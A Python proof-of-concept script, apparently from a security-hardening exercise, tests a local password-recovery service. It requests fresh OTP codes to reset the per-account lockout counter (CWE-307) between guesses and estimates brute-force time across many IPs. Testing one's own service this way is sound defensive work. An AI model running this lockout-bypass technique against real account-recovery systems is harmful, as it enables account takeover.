"""
Attack #7b — RESETTING THE OTP LOCKOUT BY ASKING FOR A NEW CODE  (CWE-307)
Target: /forgot-password + /verify-otp on 127.0.0.1:5000

Premise
-------
A lockout only works if the attacker cannot reset it. The first hardening
attempt (hardened/v1_first_attempt_account_recovery.py) kept the failure
counter ON THE CHALLENGE:

    OTP_CHALLENGES[email] = {"otp_hash": ..., "attempts": 0, "locked_until": 0.0}

and wrote that fresh record on EVERY /forgot-password, which had no limit of
its own. So the attacker makes 4 wrong guesses, asks for a new code (counter
back to 0, lock cleared), makes 4 more, and so on. The 5-try lockout never
fires; only the 20/min per-IP cap is left, and IPs are cheap.

This is a flow-logic bug inside a rate-limit fix: the control exists, but it
is keyed to an object the attacker can recreate at will.

What this script proves
-----------------------
It runs CYCLES rounds of (new code, 4 wrong guesses) against one account and
counts how many wrong guesses the server evaluated. If that exceeds the
per-account cap of 5 with no 429, the lockout is bypassable, and the script
works out how long a full crack takes at the per-IP rate that remains.

Runs unmodified against a fresh instance. It sends 16 guesses, under the
20/min per-IP cap, so the per-IP limiter is not what stops it.
"""

import math
import requests

BASE = "http://127.0.0.1:5000"
VICTIM = "victim@corp.example"
CYCLES = 4
GUESSES_PER_CYCLE = 4
ACCOUNT_CAP = 5            # the hardened build's advertised per-account cap
IP_CAP_PER_MIN = 20        # the hardened build's per-IP cap on /verify-otp


def main():
    print("=" * 68)
    print("ATTACK #7b - Reset the OTP lockout by requesting a fresh code")
    print("Target:", BASE)
    print("=" * 68)

    evaluated = 0           # wrong guesses the server actually checked (400)
    blocked = 0             # guesses refused by a lock / throttle (429)
    guess = 999999
    for c in range(1, CYCLES + 1):
        requests.post(f"{BASE}/forgot-password", json={"email": VICTIM})
        statuses = []
        for _ in range(GUESSES_PER_CYCLE):
            r = requests.post(f"{BASE}/verify-otp",
                              json={"email": VICTIM, "otp": f"{guess:06d}"})
            guess -= 1
            statuses.append(r.status_code)
            if r.status_code == 200:
                print(f"    (guess {guess + 1:06d} happened to be right - lucky, rerun)")
                return
        evaluated += statuses.count(400)
        blocked += statuses.count(429)
        print(f"[*] cycle {c}: new code requested, then {GUESSES_PER_CYCLE} wrong guesses -> {statuses}")

    print(f"\n[*] wrong guesses the server evaluated: {evaluated}")
    print(f"    guesses refused with 429:           {blocked}")
    print(f"    advertised per-account cap:         {ACCOUNT_CAP}")

    print("\n" + "-" * 68)
    if evaluated > ACCOUNT_CAP and blocked == 0:
        minutes = math.log(2) * 1_000_000 / IP_CAP_PER_MIN
        print("[+] ATTACKER GAIN - the per-account lockout never fired. Each new")
        print("    code reset the counter, so the only limit left is the per-IP cap.")
        print(f"    At {IP_CAP_PER_MIN} guesses/min from ONE IP a 50% crack takes "
              f"~{minutes / 1440:.0f} days;")
        print(f"    from 50 IPs ~{minutes / 50 / 60:.0f} hours. (extrapolated from the cap,")
        print("    not run end to end.) Noisy - the victim gets a mail per cycle -")
        print("    but noise is detection, not prevention. (CWE-307)")
    else:
        print(f"[-] Lockout held: only {evaluated} wrong guesses were evaluated across")
        print(f"    {CYCLES} fresh codes. The failure budget belongs to the account and")
        print("    is not reset by requesting a new code.")
    print("-" * 68)


if __name__ == "__main__":
    main()
